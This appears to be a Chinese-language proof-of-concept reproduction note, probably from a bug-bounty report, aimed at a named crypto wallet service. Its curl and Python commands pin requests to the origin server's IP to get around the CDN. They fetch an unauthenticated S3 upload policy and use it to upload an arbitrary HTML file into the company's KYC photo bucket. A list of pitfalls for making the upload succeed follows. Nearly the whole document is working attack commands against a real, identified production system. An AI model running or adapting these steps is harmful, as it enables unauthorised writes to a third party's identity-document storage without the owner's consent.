## 复现命令（Git Bash / curl）

```bash
# 1) 领策略（目标 CloudFront 挂停服页时固定源站）
curl -sS --connect-to cloud.mathwallet.org:443:47.243.103.241:443 \
  'https://cloud.mathwallet.org/api/apiTools/getOssUploadPolicy?flag=kyc' -o policy.json

# 2) 解析字段
python3 - <<'PY'
import json;p=json.load(open('policy.json'))
print(p['endpoint'],p['folder'],p['acl']);print(p['Policy'][:40])
PY

# 3) 按策略 POST（60s 内）
# fields: key=kycPhotos/<name>.html acl=private Policy X-Amz-Credential X-Amz-Algorithm X-Amz-Date X-Amz-Signature
# file 部分 Content-Type: text/html
curl -sS -D - -o /dev/null -X POST 'https://mathwallet-aws.s3.amazonaws.com/' \
  -F 'key=kycPhotos/poc.html' -F "acl=$(python3 -c "import json;print(json.load(open('policy.json'))['acl'])")" \
  -F "Policy=$(python3 -c "import json;print(json.load(open('policy.json'))['Policy'])")" \
  -F "X-Amz-Credential=$(python3 -c "import json;print(json.load(open('policy.json'))['X-Amz-Credential'])")" \
  -F "X-Amz-Algorithm=$(python3 -c "import json;print(json.load(open('policy.json'))['X-Amz-Algorithm'])")" \
  -F "X-Amz-Date=$(python3 -c "import json;print(json.load(open('policy.json'))['X-Amz-Date'])")" \
  -F "X-Amz-Signature=$(python3 -c "import json;print(json.load(open('policy.json'))['X-Amz-Signature'])")" \
  -F 'file=@poc.html;type=text/html'
# 预期 204 + ETag + Location

# 4) 读侧验证（预期全 403 / 404）
curl -sS -o /dev/null -w '%{http_code}\n' 'https://mathwallet-aws.s3.us-east-2.amazonaws.com/kycPhotos/poc.html'
curl -sS -o /dev/null -w '%{http_code}\n' 'http://mathwallet-aws.s3-website.us-east-2.amazonaws.com/kycPhotos/poc.html'
# 403 / 404 NoSuchWebsiteConfiguration
```

## 坑
- success_action_status 不在策略 conditions 内会 403 "Extra input fields"；不要加。
- 策略 60s 过期；每次上传前重新领。
- acl 被策略钉死 private，带 x-amz-acl: public-read 会 400 InvalidRequest。
- CloudFront 对任意路径返回 200 停服页（缓存错误页），不能据此判定对象可读。
- S3 REST 对存在/不存在对象都回 403 AccessDenied，无 key 枚举 oracle。